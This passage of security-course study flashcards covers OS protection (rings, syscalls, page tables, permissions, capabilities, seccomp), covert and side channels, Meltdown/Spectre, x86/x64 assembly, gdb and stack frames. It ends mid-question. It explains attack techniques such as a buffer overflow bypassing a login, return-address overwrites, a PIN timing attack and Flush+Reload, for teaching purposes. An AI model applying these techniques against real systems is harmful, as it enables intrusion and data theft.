**A5:** The process cannot read directly from the disk (execution privileges), so it asks the OS via a system call. The system call handler decides based on resource permissions.

### Execution privileges

**Q6:** Why must the HLT instruction be privileged?
**A6:** HLT stops the processor until the next interrupt. If it were not privileged, any process could repeatedly stop the CPU and halt the system.

**Q7:** Why must MOV to control registers (CR0, CR3) be privileged?
**A7:** Control registers configure the internal behavior of the CPU, which no user process should be able to modify.

**Q8:** What are privilege rings?
**A8:** Protection levels enforced by the CPU in hardware. Intel designed four: ring 0 (most privileges, kernel) to ring 3 (least privileges, user). They separate privileged from less privileged code.

**Q9:** Which rings were planned for drivers, and which rings are used in practice?
**A9:** Rings 1 and 2 were planned for device drivers. In practice OSes use only ring 0 (kernel) and ring 3 (user), so drivers also run in ring 0.

**Q10:** Why do OSes use only two rings, and where do negative rings come from?
**A10:** Some CPU vendors offer just two rings, which forced OSes to this downgrade in security. Additional rings (-1, etc.) come with virtualization.

**Q11:** What is ring-3 code not allowed to do?
**A11:** Execute several privileged instructions, access other processes' address spaces, do direct I/O, or directly access ring-0 code and data or physical memory.

### System calls

**Q12:** What are system calls, and why are they needed?
**A12:** The interface between user and kernel land. User processes need system functions (processes, files, memory, networking), and the kernel decides whether the action is allowed.

**Q13:** Describe the three steps of a system call.
**A13:** (1) The unprivileged process invokes a predefined system call. (2) It traps to the OS: the CPU elevates privileges (CPL bits in x86) and runs the system call handler. (3) The handler performs the operation and returns; the CPU downgrades the privileges (sysret).

**Q14:** How is a system call invoked on Linux x64?
**A14:** Put the system call number into `rax` and the first arguments into `rdi`, `rsi`, `rdx`, then execute the `syscall` instruction.

**Q15:** Name common Linux x64 system calls with their numbers.
**A15:** 0 read, 1 write, 2 open, 3 close, 9 mmap, 41 socket, 57 fork, 59 execve, 60 exit, 62 kill.

**Q16:** What are the arguments of the system calls read and write?
**A16:** File descriptor `fd` (rdi), buffer `buf` (rsi), number of bytes `count` (rdx).

### Virtual memory

**Q17:** Why is physical addressing without virtual memory insecure?
**A17:** A process could access arbitrary memory and thus read and modify data and code of other processes and the kernel.

**Q18:** What is a page, and how large is it typically?
**A18:** A chunk of contiguous memory, typically 4 KiB. Larger pages are possible (e.g., HugeTLB).

**Q19:** How does virtual memory isolate processes?
**A19:** Every process has its own virtual address space, and its own page table maps virtual to physical pages. The same virtual address can map to different physical pages; the OS decides what is shared.

**Q20:** What does the CR3 register contain, and why is MOV CR3 privileged?
**A20:** The root of the current process's page table, loaded by the kernel on every context switch. It is privileged so that a process cannot install its own page table.

**Q21:** What happens if a process accesses a virtual address without a translation?
**A21:** An access fault (page fault) occurs, and the kernel takes over.

**Q22:** What do the page table entry bits P, R/W, U/S and NX mean?
**A22:** P (bit 0): page is present in physical memory. R/W (bit 1): writable, otherwise read-only. U/S (bit 2): user-accessible, otherwise kernel only. NX/XD (bit 63): not executable.

**Q23:** What is the PFN in a page table entry?
**A23:** The physical frame number (bits 12-51): `[+]` it says which physical page the virtual page maps to.

**Q24:** How can the kernel react to a page fault?
**A24:** Legitimate: load the page from disk, copy-on-write, grow the stack. Illegitimate: kill the process with SIGSEGV ("Segmentation fault").

**Q25:** How do Windows and Linux split the 64-bit virtual address space?
**A25:** Lower half: user land, content specific to the process. Upper half: kernel, content identical for all processes. Each half is 128 TiB; the range in between is unused.

**Q26:** What is canonical addressing?
**A26:** Only 48 bits are used; the upper 16 bits are copies of the 17th most significant bit (sign extension). 0: user land, up to 0x00007fffffffffff. 1: kernel, from 0xffff800000000000.

**Q27:** Why was the kernel classically mapped into every process, and how is it protected?
**A27:** System calls then need no page table switch and are fast. Kernel pages have U/S = 0, so ring-3 access causes a page fault.

**Q28:** What is W^X?
**A28:** No page is writable and executable at the same time. Injected code on the stack or heap therefore cannot run (NX).

**Q29:** SMEP vs. SMAP?
**A29:** SMEP: the kernel may not execute user pages. SMAP: the kernel may not access user pages, except explicitly (e.g., `copy_from_user()`).

**Q30:** What is Kernel Page-Table Isolation (KPTI)?
**A30:** The mitigation against Meltdown: two page tables per process. The user-mode table maps only a tiny kernel entry stub; CR3 is switched on kernel entry and exit.

**Q31:** What are stack and heap used for?
**A31:** Stack: function parameters, local and temporary variables, return addresses. Heap: dynamically allocated memory (`malloc()` allocates, `free()` releases).

**Q32:** In which direction does the stack grow?
**A32:** Towards lower addresses. `[+]` The slide figure says "upward" because low addresses are drawn at the top. The heap grows in the opposite direction.

### Resource permissions & protection domains

**Q33:** What do resource permissions determine?
**A33:** The ways in which a subject (e.g., user or process) can interact with an object (e.g., file).

**Q34:** What is a protection domain?
**A34:** A set of (object, rights) pairs, where rights are the operations a subject is allowed to perform on the object. Users and processes are assigned to a domain.

**Q35:** What is a protection matrix, and how can it be stored efficiently?
**A35:** Rows are domains, columns are objects, cells are rights. Since it is usually sparse, it is stored by column (Access Control Lists) or by row (Capabilities).

**Q36:** ACL vs. capabilities?
**A36:** ACL: per object, stores which domains have which rights. Capabilities: per domain, stores the access rights to objects.

### UNIX file permissions

**Q37:** What is an inode?
**A37:** A control structure that contains the meta information of a file. All types of UNIX files, including directories, are maintained as inodes.

**Q38:** What do the 9 protection bits of a UNIX file specify?
**A38:** Read, write and execute rights (rwx) for owner, group and others.

**Q39:** Explain `-rw-r----- 1 user1 group1 ... file.txt`.
**A39:** The owner user1 may read and write, members of group1 may only read, and others have no access.

**Q40:** What does the sticky bit (t) on a directory do?
**A40:** Only the owner of a file or of the directory can delete, alter or rename files in it. `[+]` Typical example: /tmp.

**Q41:** Which problem does the SUID bit solve? Use the password change as an example.
**A41:** Users need more privileges in a predefined, controlled manner. Password hashes are in /etc/shadow, which only root can write, yet every user must be able to change their own password.

**Q42:** What does the SUID bit do?
**A42:** The process is started with the privileges of the executable file's owner instead of those of the user who starts it. SGID: the same for the group.

**Q43:** Real vs. effective user ID?
**A43:** Real ID: the user who started the process. Effective ID: determines whose permissions the process actually uses. They are usually equal; with SUID they differ.

**Q44:** Explain `-rwsr-xr-x 1 root root ... /usr/bin/passwd`.
**A44:** The `s` is the SUID bit: anyone can execute passwd, and it then runs with root privileges. Only root can modify the file itself. The program ensures that users change only their own password.

**Q45:** Why is SUID root dangerous?
**A45:** UID 0 bypasses all permission checks. passwd only needs to write /etc/shadow but can do everything, so any bug in a SUID-root program can lead to a full system compromise.

### Linux capabilities & extended ACLs

**Q46:** What are Linux capabilities?
**A46:** Root's power split into about 40 separate privileges. The kernel checks the capability instead of the UID, following the principle of least privilege.

**Q47:** What do CAP_NET_BIND_SERVICE, CAP_NET_RAW, CAP_KILL and CAP_CHOWN allow?
**A47:** Bind to ports < 1024; raw sockets (ping, packet sniffing); send signals to any process; change file owners.

**Q48:** What do CAP_DAC_OVERRIDE, CAP_SYS_PTRACE and CAP_SYS_ADMIN allow?
**A48:** Bypass file read/write/execute checks; trace/inspect any process; many admin operations such as mount ("the new root").

**Q49:** How do file capabilities replace SUID? Give an example.
**A49:** Capabilities are attached to an executable, which then gets only these privileges and not full root. Example: `sudo setcap cap_net_bind_service=+ep /tmp/srv` lets a web server bind port 80. `getcap` displays them.

**Q50:** Which capabilities are root-equivalent?
**A50:** CAP_SYS_ADMIN, CAP_SYS_MODULE, CAP_SETUID and CAP_DAC_OVERRIDE (can overwrite /etc/shadow).

**Q51:** Where are capabilities widely used?
**A51:** Container runtimes (Docker) drop most capabilities by default; systemd services set them via `CapabilityBoundingSet=` / `AmbientCapabilities=`.

**Q52:** Why are extended ACLs needed, and what do they allow?
**A52:** Classic permissions are too coarse-grained, as a file can belong to only one group. Extended ACLs grant permissions to an arbitrary number of domains and are checked in addition to the classic ones.

**Q53:** What does `setfacl -m u:bob:r,u:alice:rw file.txt` do?
**A53:** It gives bob read access and alice read/write access to file.txt.

### DAC, MAC, SELinux & AppArmor

**Q54:** DAC vs. MAC?
**A54:** Discretionary Access Control: owners can change the privileges of their resources. Mandatory Access Control: only administrators can change policies.

**Q55:** Give one example each for DAC and MAC.
**A55:** DAC: Facebook users choose with whom to share images; UNIX file permissions. MAC: a bank administrator defines which clerk sees which account, and clerks cannot delegate this; SELinux, AppArmor.

**Q56:** What is SELinux, and how does it enforce its rules?
**A56:** It adds MAC to Linux (Fedora, RHEL, Android). Program-specific policies define what a program may do. They are enforced in the kernel by hooking accesses to kernel objects; in enforcing mode, violations are denied and logged.

**Q57:** What does this SELinux rule mean? `allow postgresql_t postgresql_port_t : tcp_socket { name_bind } ;`
**A57:** PostgreSQL processes may bind a TCP socket on the PostgreSQL port.

**Q58:** What is AppArmor, and which modes does it have?
**A58:** A MAC implementation (Ubuntu, Debian) with per-program profiles identified by the program's path. Programs without a profile run unconfined. Modes: enforce (deny + log) and complain (log only).

### Process isolation

**Q59:** What are the two goals of process isolation?
**A59:** Protect a process from access by other processes, and confine a process even if it misbehaves (e.g., after exploitation).

**Q60:** How does isolation between processes of the same user differ in Linux and Windows?
**A60:** Linux: they can see and stop each other but typically cannot read each other's memory. Windows: they can read and write each other's memory (`ReadProcessMemory()` / `WriteProcessMemory()`).

**Q61:** Which Linux features allow cross-process memory reads, and what restricts them?
**A61:** `ptrace`, `/proc/<pid>/mem` and `process_vm_readv`. Distributions typically restrict them with Yama.

**Q62:** How does Android isolate apps?
**A62:** Each app has its own user (domain). Users act as access boundary and cannot stop, read or write each other's processes.

**Q63:** What does chroot do?
**A63:** It changes the apparent root directory of a process and its children, so they cannot access resources above it. Required system files must be copied into the new environment.

**Q64:** Why is chroot not a strong security feature?
**A64:** File descriptors opened before chroot leak handles to the entire file system; opened directories that are later moved out of the chroot allow an escape; and root users can escape anyway.

**Q65:** What is seccomp, and what is its benefit?
**A65:** It restricts the set of system calls a process can perform. Programs need far fewer system calls than exist, so the attack surface after exploitation is reduced.

**Q66:** Default (strict) seccomp vs. seccomp-BPF?
**A66:** Strict: only `exit()`, `sigreturn()`, `read()` and `write()`. seccomp-BPF: configurable policy of allowed system calls and their arguments (without dereferencing memory).

**Q67:** Who uses seccomp?
**A67:** Containers (Docker, Podman), browsers (Firefox, Chrome), OpenSSH, QEMU.

**Q68:** What are kernel namespaces?
**A68:** They limit a process's view of the rest of the system, so that its container seems to be a new system. The basis for Docker and Podman.

**Q69:** Name four Linux namespaces and what they separate.
**A69:** pid: view on processes. net: network configuration. mnt: view on the file system. user: view on system users.

### Confinement & covert channels

**Q70:** What is the confinement problem?
**A70:** Preventing a confined process from leaking information that its user considers confidential. Example: client C must give sensitive data to server S, which C does not trust.

**Q71:** Can a process be fully isolated?
**A71:** No, full isolation is impossible. Two almost inevitable types of leakage remain: intentional (covert channels) and unintended (side channels).

**Q72:** What is a covert channel, and why do covert channels exist?
**A72:** A path of communication that was not designed for communication, used between a confined and a collaborating process. They exist mostly because processes share resources.

**Q73:** Explain the covert channel via file locking.
**A73:** Both processes share a file system. Per agreed time frame, the sender locks a file for bit 1 or unlocks it for bit 0. The receiver checks whether the file is locked.

**Q74:** Explain the covert channel via CPU modulation.
**A74:** Both processes share the CPU. Per agreed time frame, the sender uses the CPU heavily for bit 1 or not at all for bit 0. The receiver observes the CPU load.

### Side channels

**Q75:** What is a side channel attack?
**A75:** An attacker infers secret information from observable meta-data of a process, such as CPU load, memory consumption, cache behavior or time.

**Q76:** Covert channel vs. side channel?
**A76:** Covert channel: the sender leaks intentionally and cooperates. Side channel: the victim leaks unintentionally.

**Q77:** Why does a PIN check that aborts at the first wrong digit leak the PIN?
**A77:** The more leading digits are correct, the longer it runs. If 1000 takes longer than 0000 and 2000, the first digit is 1. If 1200 takes longer than 1100, the second is 2, and so on.

**Q78:** How many attempts does the timing attack need for a 4-digit PIN compared to brute force?
**A78:** `[+]` At most 10 per digit, i.e., 4 · 10 = 40 instead of 10^4 = 10,000. Fix: constant-time comparison that always checks all digits.

**Q79:** Explain the Flush+Reload attack.
**A79:** A and B share a library. (1) B flushes function F from the cache (`clflush`). (2) B waits. (3) B accesses F and measures the time. Fast: F was cached, so A used it. Slow: A did not use F.

**Q80:** How can Flush+Reload break RSA?
**A80:** It observes the square-and-multiply steps and thus leaks the secret exponent k in m^k mod n. `[+]` A multiply happens only if the key bit is 1.

### Transient execution: Meltdown & Spectre

**Q81:** Why do out-of-order and speculative execution leak data?
**A81:** The CPU executes instructions before knowing whether they are allowed or needed. Wrong results are rolled back, but the microarchitectural state, e.g., the cache, is not.

**Q82:** What is the three-step recipe of transient execution attacks?
**A82:** (1) Make the CPU transiently access a secret. (2) Encode it into the cache by accessing `probe[secret * 4096]`. (3) Recover it with Flush+Reload: which of the 256 pages is cached?

**Q83:** Why is the secret multiplied by 4096, and why are there 256 pages?
**A83:** `[+]` One byte has 256 possible values, and each value gets its own 4 KiB page, so the accesses can be told apart reliably in the cache.

**Q84:** What is Meltdown, and how does it work?
**A84:** It reads kernel memory from user space. On affected CPUs, the fault for the forbidden access (U/S = 0) is raised only when the instruction retires; until then, dependent instructions already use the secret. It bypasses the U/S check.

**Q85:** Which CPUs are affected by Meltdown, and what is the mitigation?
**A85:** Mainly Intel (some ARM, IBM POWER), not AMD. Mitigation: KPTI, so the kernel is no longer mapped in user-mode page tables. Newer CPUs are fixed in hardware.

**Q86:** What is the idea of Spectre?
**A86:** To trick the victim into speculatively leaking its own secrets.

**Q87:** Explain Spectre variant 1 for `if (x < array1_size) y = array2[array1[x] * 4096];`
**A87:** Bounds check bypass: (1) train the branch predictor with valid x; (2) call with an out-of-bounds x; (3) the CPU predicts "in bounds" and transiently reads `array1[x]`; (4) the secret is encoded in the cache via array2.

**Q88:** Which CPUs does Spectre affect, and how can it be mitigated?
**A88:** Virtually all modern CPUs (Intel, AMD, ARM). There is no single fix: speculation barriers, index masking, retpoline, etc.

**Q89:** Compare Meltdown and Spectre.
**A89:** Meltdown: the attacker's own code reads kernel memory, mainly on Intel, fixed by KPTI. Spectre: the victim's code is tricked into leaking its secrets, on virtually all CPUs, no single fix.

---

# 07 Software Security #1: Intro to x86/x64 Assembly

### Introduction to software security

**Q1:** What is a weird machine?
**A1:** A program that shows functionality its developers did not intend, triggered by unexpected input. Any non-intended behavior can be interpreted as software abuse.

**Q2:** Why do weird machines exist at all?
**A2:** There is no rigorous specification of the intended behavior, so programs (especially vulnerable ones) may have unintended functionality.

**Q3:** Describe the threat model: goals and means of defenders and attackers.
**A3:** Defenders: avoid unintended functionality by removing vulnerabilities or preventing their abuse. Attackers: turn the program into a weird machine (execute arbitrary code, bypass authentication, crash) by interacting with it, e.g., via file or network inputs.

**Q4:** An attacker can write to non-intended memory locations. Which three attack types are possible?
**A4:** Data-only attacks: modify data so that existing code behaves differently. Code injection attacks: add new code. Code reuse attacks: reuse existing code for new functionality.

**Q5:** A function has `char password[8]` followed in memory by `int auth_success = 0`. Why does the input "ABCDEFGH1" bypass the login?
**A5:** The first 8 bytes fill the buffer, and the 9th byte overflows into auth_success. It is now non-zero, so `return auth_success != 0` reports success. This is a data-only attack.

**Q6:** How does a code injection attack on the stack work?
**A6:** The attacker writes own code into the buffer and overwrites the saved return address so that `return` jumps to this code.

**Q7:** How does a code reuse attack work, and why is it needed?
**A7:** Usually attackers cannot inject executable data. Instead, they overwrite the return address with the address of existing code, e.g., `get_rich()`.

### Compilation & architectures

**Q8:** Why do we need assembly to understand software attacks?
**A8:** C source code does not show how registers, memory (stack, heap), function calls and returns, or injected code work.

**Q9:** Describe the compilation process from C to machine code.
**A9:** prog.c is compiled to assembly (prog.s), which is assembled to machine code (prog.o). Assembly is human-readable and has a 1-to-1 relation to machine code.

**Q10:** What is an Instruction Set Architecture (ISA)?
**A10:** It defines the set of instructions (assembly/machine code) available on a processor.

**Q11:** Compare RISC and CISC.
**A11:** RISC: simple single-purpose instructions, load-and-store (no arithmetic combined with memory access), few cycles per instruction, large code, constant length (4 bytes). CISC: compound instructions, memory access and arithmetic combined, more cycles per instruction, small code, variable length (1-15 bytes).

**Q12:** Assign MIPS, ARM, RISC-V and x86 to RISC or CISC.
**A12:** RISC: MIPS (legacy), ARM (e.g., Apple), RISC-V (open source). CISC: x86 (Intel, AMD).

**Q13:** What characterizes the Von Neumann architecture, and why is it a security problem?
**A13:** The same memory holds data and instructions. Malicious data can therefore be "accidentally" executed as code.

**Q14:** What do the sections .data, .bss and .text contain?
**A14:** .data: initialized variables. .bss: uninitialized variables. .text: the program code.

**Q15:** Explain: `mov eax, 4; mov ebx, 1; mov ecx, msg; mov edx, len; int 0x80`.
**A15:** A 32-bit Linux system call: sys_write (4) to stdout (1) with a pointer to the message and its length; `int 0x80` calls the kernel. `[+]` On x64, write has the number 1 and is called via `syscall`.

### Registers

**Q16:** What are registers?
**A16:** Small high-speed memory built into the CPU, 32 bits (x86) or 64 bits (x64) wide, used as temporary storage.

**Q17:** Which parts of rax do eax, ax, ah and al address?
**A17:** rax: bits 0-63. eax: bits 0-31. ax: bits 0-15. ah: bits 8-15. al: bits 0-7.

**Q18:** How large are byte, word, double word and quad word on Intel?
**A18:** 8, 16, 32 and 64 bits.

**Q19:** What are the traditional purposes of rax, rbx, rcx, rdx, rsi and rdi?
**A19:** rax: accumulator. rbx: base address. rcx: counter (loops). rdx: data (I/O, mul/div). rsi: source. rdi: destination.

**Q20:** What are rbp, rsp and rip?
**A20:** rbp: base pointer (frame pointer). rsp: stack pointer (top of the stack). rip: instruction pointer (points to the next instruction).

**Q21:** Which general-purpose registers did x64 add, and how are parts of r10 addressed?
**A21:** r8 to r15. r10d: lower 32 bits. r10w: lower 16 bits. r10b: lower 8 bits.

**Q22:** Which special-purpose registers exist besides rip?
**A22:** The 16-bit segment registers CS (code), DS (data), SS (stack), ES/FS/GS, and the flags register (RFLAGS/EFLAGS).

### Operands & memory access

**Q23:** What is the operand order in Intel notation?
**A23:** `<OPCODE> <destination>, <source>`. Example: `mov eax, ebx` copies ebx into eax. AT&T notation swaps the order and uses % symbols.

**Q24:** Name the three operand types with examples.
**A24:** Immediate: `mov rax, 0x18`. Register: `mov rax, rbx`. Memory: `mov rax, [0xffff]` (explicit address) or `mov rax, [rbx]` (dereferencing a pointer in a register).

**Q25:** Why is `mov [rax], [rbx]` invalid?
**A25:** Only a single memory access per instruction is allowed. The value must be copied via a register: `mov rcx, [rbx]`, then `mov [rax], rcx`.

**Q26:** Name the three classes of x86 instructions.
**A26:** Data movement and memory (mov), arithmetic/logic (add), control flow (call).

**Q27:** What do `mov`, `xchg`, `push` and `pop` do?
**A27:** mov copies a value. xchg swaps two values. push stores a value on the stack; pop loads the top of the stack into a register. push and pop also adjust rsp.

**Q28:** What is the general formula for memory addresses in x86?
**A28:** Base + Index * Scale + Displacement. Base and index are registers, scale is 1, 2, 4 or 8, and the displacement is a signed offset (up to 32 bits). Any subset is allowed.

**Q29:** Compute the address in `[rbx + rcx*2 + 0x1000]` for rbx = 0x2000 and rcx = 4.
**A29:** 0x2000 + 4 · 2 + 0x1000 = 0x3008.

**Q30:** What is the difference between `mov rax, [rbx]` and `lea rax, [rbx]`?
**A30:** mov loads the value stored at the address in rbx. lea only computes the address and puts it into rax; it never dereferences memory. `lea rax, [rbx]` is equivalent to `mov rax, rbx`.

**Q31:** What is lea typically used for, and does it affect flags?
**A31:** Computing addresses and simple multiplications and additions, e.g., `lea rax, [rbx+rcx*2+0x1000]`. The destination must be a register. It affects no flags (neither does mov).

**Q32:** `arr1: dw 0xABCD, 0x1122, 0x6699, 0x44FF`. What does `mov cx, [arr1 + rdx*2]` load if rdx = 2?
**A32:** 0x6699, the third element. Scale 2 is used because each element is 2 bytes wide (dw = define word).

### Integer representation

**Q33:** Big endian vs. little endian?
**A33:** Big endian: the most significant byte comes first (lowest address). Little endian: the least significant byte comes first. x64 CPUs use little endian.

**Q34:** How is 0x0123456789ABCDEF stored in memory on x64?
**A34:** Little endian: EF CD AB 89 67 45 23 01.

**Q35:** How are signed integers represented, and when do signed and unsigned interpretation differ?
**A35:** As two's complement. Values below 2^(regsize-1) are identical; values from 2^(regsize-1) on are interpreted differently, as negative numbers when signed.

**Q36:** Interpret 0xFFFFFFFFFFFFFFFF and 0x8000000000000000 as unsigned and signed.
**A36:** 0xFFFFFFFFFFFFFFFF: 2^64 - 1 unsigned, -1 signed. 0x8000000000000000: 2^63 unsigned, -2^63 signed.

### Arithmetic & logic

**Q37:** What do `add rax, rbx`, `sub rax, [rbx]`, `inc` and `dec` do?
**A37:** rax = rax + rbx. rax = rax - value at address rbx. inc adds 1, dec subtracts 1.

**Q38:** What do `mul rcx` and `div rcx` compute?
**A38:** mul: rdx:rax = rax · rcx. div: rax = rdx:rax / rcx, with the remainder in rdx. rax and rdx are implicit operands.

**Q39:** Why does mul need two registers for the result?
**A39:** The product of two 64-bit numbers can be larger than 64 bits. rdx holds the 64 most significant bits, rax the 64 least significant bits.

**Q40:** Name the bitwise and shift instructions.
**A40:** `and`, `or`, `xor`, `not` (flips all bits), `shl rcx, 3` (shift left by 3 bits), `shr rcx, 4` (shift right by 4 bits).

**Q41:** What does `xor rax, rax` do?
**A41:** It sets rax to 0, since every value XORed with itself is 0.

### Control flow & flags

**Q42:** Which instructions change the control flow unconditionally?
**A42:** `call fun` (call a function), `ret` (return), `jmp addr` (goto).

**Q43:** Which two components does a conditional operation consist of?
**A43:** A comparison instruction that sets the flags (cmp, test), followed by a conditional jump that acts on the flags.

**Q44:** What does `cmp x, y` do?
**A44:** It computes x - y and sets only the flags; the operands stay unchanged.

**Q45:** What does `test x, x` do, and what is it used for?
**A45:** It computes x & x and sets only the flags. Used to check whether x is zero (ZF = 1).

**Q46:** rax = 0 and rbx = 1. Which flags does `cmp rax, rbx` set?
**A46:** ZF = 0, CF = 1, OF = 0. The unsigned subtraction 0 - 1 needs a borrow, so CF is set. `[+]` SF is also 1, as the result is negative.

**Q47:** When do je/jz and jne/jnz jump?
**A47:** je/jz: if ZF = 1 (a == b). jne/jnz: if ZF = 0 (a != b).

**Q48:** Which conditional jumps are for signed and which for unsigned numbers?
**A48:** Signed: jg, jge, jl, jle (greater/less). Unsigned: ja, jae, jb, jbe (above/below).

**Q49:** Which flag conditions do jg, jge, jl and jle test?
**A49:** jg: ZF = 0 and SF = OF. jge: SF = OF. jl: SF ≠ OF. jle: ZF = 1 or SF ≠ OF.

**Q50:** Which flag conditions do ja, jae, jb and jbe test?
**A50:** ja: CF = 0 and ZF = 0. jae: CF = 0. jb: CF = 1. jbe: CF = 1 or ZF = 1.

**Q51:** Translate to assembly: `if (i == 3333) { i = 100; }` with i in eax.
**A51:** `cmp eax, 3333`; `jnz iffin`; `mov eax, 100`; `iffin:`. The condition is inverted: the code jumps over the block if it is not met.

### Debugging with gdb

**Q52:** What are gdb and gef?
**A52:** gdb: the universal debugger for Linux; it steps through a program (source code or assembly) and shows its state. gef: an extension with additional commands and a better user interface.

**Q53:** What do the gdb commands `run`, `start`, `c` and `fin` do?
**A53:** run: start until a breakpoint. start: start until main(). c: continue until the next breakpoint. fin: continue until the end of the function.

**Q54:** What is the difference between `si` and `ni` in gdb?
**A54:** Both execute a single instruction. si follows a call into the function, ni continues after the call.

**Q55:** How do you set breakpoints and watchpoints in gdb?
**A55:** `b main` or `b *0x8048000` (function or address). `rwatch *addr` stops on reads, `awatch *addr` on reads and writes.

**Q56:** What do `x/20x $rsp` and `x/s 0x80485f7` show in gdb?
**A56:** 20 elements at the stack pointer in hex; the string at the address up to the first \x00.

**Q57:** Which size modifiers does the gdb command x support?
**A57:** b, h, w, g for 1, 2, 4 and 8 bytes.

**Q58:** How do you display memory mappings, search memory and change values in gdb/gef?
**A58:** Mappings: `info proc mappings` (gdb) or `vmm` (gef). Search: `search-pattern` (gef). Change: `set $rip = 0x41414141` or `set {int}0x8048000 = 0x90`.

**Q59:** Which permissions do code and stack typically have in the vmm output?
**A59:** Code (.text) is r-x: executable but not writable. The stack is rw-: writable but not executable. `[+]` This is W^X.

**Q60:** Why do stack addresses in gdb differ from those in a normal run?
**A60:** gdb changes the environment: it may disable ASLR, its environment variables shift the stack, and its sockets change file descriptor numbers.

### Appendix: flags & control structures

**Q61:** What do the flags CF, OF, SF and ZF mean?
**A61:** CF: unsigned result too large or below zero (carry/borrow). OF: signed result too large or too small. SF: sign of the result (1 = negative). ZF: result is zero.

**Q62:** What do the flags AF, PF, TF, IF and DF mean?
**A62:** AF: carry from the lower to the upper half byte. PF: even number of set bits. TF: single stepping for debugging. IF: interrupts enabled. DF: 1 = auto decrement, 0 = auto increment.

**Q63:** Translate to assembly: `if (i == 3333) { i = 100; } else { i = 200; }` with i in eax.
**A63:** `cmp eax, 3333`; `jnz elseblock`; `mov eax, 100`; `jmp eliffin`; `elseblock: mov eax, 200`; `eliffin:`. The jmp prevents the else block from being executed after the if block.

**Q64:** Name three ways to implement a switch statement in assembly.
**A64:** Naive: check each case in sequence. Jump table: for simple, continuous cases (1, 2, 3, ...). Binary search: for complex, sparse cases.

**Q65:** Explain `cmp rax, 3; ja def; jmp [jumptable + rax*8]`.
**A65:** A switch with a jump table: values above 3 go to the default case. Otherwise, the code jumps to the address stored in table entry rax; each entry is 8 bytes.

**Q66:** How do while/for and do...while loops differ in assembly?
**A66:** while/for: the condition is checked at the start, and a jmp at the end goes back to the check. do...while: the condition is checked at the end, so a single conditional jump suffices. Compilers may therefore convert while loops into do...while loops.

**Q67:** What does this compute? `xor rax, rax; xor rbx, rbx; check: cmp rax, 10; jae fin; add rbx, rax; inc rax; jmp check; fin:`
**A67:** A for loop that sums up 0 to 9: rbx = 45.

---

# 08 Software Security #2: Function Calls and Data Structures

### Stack

**Q1:** What are caller and callee, and which three questions must be solved for a function call?
**A1:** The caller calls the callee. How are arguments passed? How is the value returned? Where does execution continue after the callee has finished?

**Q2:** What is the stack?
**A2:** Memory in LIFO layout that grows to lower addresses. It stores local variables, function arguments, return addresses, etc. rsp points to the top, i.e., the last element.

**Q3:** What happens to rsp on push and pop?
**A3:** push decreases rsp by the number of bytes (8 by default in x64) and stores the value. pop reads the value and increases rsp.

**Q4:** rsp = 0x7ffe1000. What is rsp after `push rax; push rbx; pop rcx`, and what is in rcx?
**A4:** 0x7ffe1000 - 8 - 8 + 8 = 0x7ffe0ff8. rcx contains the value of rbx (LIFO).

**Q5:** What is the result of: `lea rax, [myvar]; push 0xbabe; push rax; pop rax; pop qword [myvar]`?
**A5:** rax still contains the address of myvar, and myvar = 0xBABE. rsp is back at its initial value.

**Q6:** By how much do `push rax` and `push ax` change rsp?
**A6:** push rax: 8 bytes (default in x64). push ax: 2 bytes.

### call & ret

**Q7:** Which two operations does `call fun` perform implicitly?
**A7:** (1) It pushes the return address, i.e., the address of the next instruction, onto the stack (rsp -= 8). (2) It jumps to the function's code.

**Q8:** What does `ret` do?
**A8:** It pops the return address from the stack and jumps to it.

**Q9:** What does `ret n` do in addition?
**A9:** It removes n more bytes from the stack, i.e., the callee cleans up stack parameters. `[+]` The CPU pops the return address first and then releases the n bytes; the slide lists the steps in the opposite order.

**Q10:** Why is the return address on the stack security-relevant?
**A10:** `[+]` ret blindly trusts the value on the stack. An attacker who overwrites the saved rip controls where execution continues.

### Calling convention (System V AMD64)

**Q11:** How are parameters and return values passed on Linux x64?
**A11:** Parameters 1-6: rdi, rsi, rdx, rcx, r8, r9. From the 7th on: on the stack. Return value: rax.

**Q12:** Callee-saved vs. caller-saved registers?
**A12:** Callee-saved (non-volatile): the callee must save and restore them, so the caller can rely on them. Caller-saved (volatile): the callee may change them freely; the caller must save them if they are still needed.

**Q13:** Which registers are callee-saved on Linux x64?
**A13:** rbx, rbp, rsp, r12-r15. All others (rax, rcx, rdx, rdi, rsi, r8-r11) are caller-saved.

**Q14:** Which registers hold the arguments of `func(3, 2)`, and how is the call written?
**A14:** `mov rdi, 3`; `mov rsi, 2`; `call func`. The result is then in rax.

### Stack frames

**Q15:** What does a stack frame contain, from low to high addresses?
**A15:** Local variables, saved rbp, saved rip (return address), and optionally function arguments (from the 7th on).

**Q16:** Where do rbp and rsp point within a stack frame?
**A16:** rbp: to the saved rbp ("start of frame"). rsp: to the lowest usable address of the current frame ("end of frame").

**Q17:** What is located at [rbp], [rbp+8], [rbp+16] and [rbp-8]?
**A17:** [rbp]: saved rbp of the caller. [rbp+8]: return address. [rbp+16]: 7th parameter, if any (otherwise part of the caller's frame). [rbp-8]: local variable.

**Q18:** Draw the stack of `summing(1, ..., 8)` with the local variables x, y, z, s after the prologue (low to high).
**A18:** x (rsp), y, z, s, rbp of main (rbp), return address in main, g = 7, h = 8. Parameters 1-6 are in registers.

**Q19:** Can you infer the order of local variables on the stack from the C code?
**A19:** No. The compiler may arrange them in a different order and add padding between them.

**Q20:** A() calls B(), and B() calls C(). How are the stack frames arranged?
**A20:** Every invocation has its own frame, and the frames are adjacent. C's frame is at the lowest addresses, A's at the highest: new frames are added towards lower addresses.

**Q21:** In which direction does writing into a buffer proceed, and why is that dangerous?
**A21:** Towards higher addresses, i.e., opposite to stack growth. An overflow therefore reaches adjacent local variables, the saved rbp, the saved rip and the frames of the callers.

**Q22:** What is the red zone?
**A22:** Ephemeral scratch space beyond rsp, i.e., at lower addresses than rsp. `[+]` In the System V AMD64 ABI it is 128 bytes.

**Q23:** Where is the stack located in the address space?
**A23:** At high user-land addresses, but not directly adjacent to the upper end (0x7FFF...FF).

### Prologue & epilogue

**Q24:** What are the function prologue and epilogue?
**A24:** Code the compiler inserts before and after the actual function code to set up and clean up the stack frame.

**Q25:** Write the function prologue and explain each step.
**A25:** `push rbp` (save the old base pointer), `mov rbp, rsp` (establish the new frame), `sub rsp, <size>` (reserve space for local variables).

**Q26:** Write the function epilogue and explain each step.
**A26:** `mov rsp, rbp` (release the local variables), `pop rbp` (restore the old base pointer), `ret` (return to the caller).

**Q27:** What does the `leave` instruction do?
**A27:** The same as `mov rsp, rbp` followed by `pop rbp`.

**Q28:** Translate `int func(int a, int b) { int z; z = a + b; return z; }` to x64 assembly (with rbp).
